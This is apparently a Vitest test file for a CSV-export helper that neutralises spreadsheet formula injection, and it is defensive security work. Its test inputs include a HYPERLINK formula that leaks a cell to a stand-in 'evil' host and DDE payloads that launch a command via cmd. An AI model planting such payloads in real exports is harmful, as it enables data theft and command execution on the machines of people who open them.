import { describe, expect, it } from "vitest";
import { csvQuotedCell, neutralizeSpreadsheetFormula } from "@/lib/csv-safe";

describe("spreadsheet formula neutraliser (SEC-15)", () => {
  it.each([
    ['=HYPERLINK("https://evil/?d="&A2,"Open")', `'=HYPERLINK("https://evil/?d="&A2,"Open")`],
    ["+cmd|' /C calc'!A0", "'+cmd|' /C calc'!A0"],
    ["-2+3+cmd|' /C calc'!A0", "'-2+3+cmd|' /C calc'!A0"],
    ["@SUM(1,1)", "'@SUM(1,1)"],
    ["\t=1+1", "'\t=1+1"],
    ["\r=1+1", "'\r=1+1"],
  ])("neutralises %j", (input, expected) => {
    expect(neutralizeSpreadsheetFormula(input)).toBe(expected);
  });

  it.each(["-5", "+919876543210", "3.14", "-0.5", "1e5", "Asha", "", "a=b"])("leaves %j alone", (input) => {
    expect(neutralizeSpreadsheetFormula(input)).toBe(input);
  });

  it("does not double-prefix a phone cell that already carries the text marker", () => {
    expect(neutralizeSpreadsheetFormula("'+919876543210")).toBe("'+919876543210");
    expect(csvQuotedCell("'+919876543210")).toBe(`"'+919876543210"`);
  });

  it("quotes, escapes and neutralises a cell", () => {
    expect(csvQuotedCell('=1+"2"')).toBe(`"'=1+""2"""`);
    expect(csvQuotedCell(null)).toBe('""');
    expect(csvQuotedCell(-12.5)).toBe('"-12.5"');
  });
});
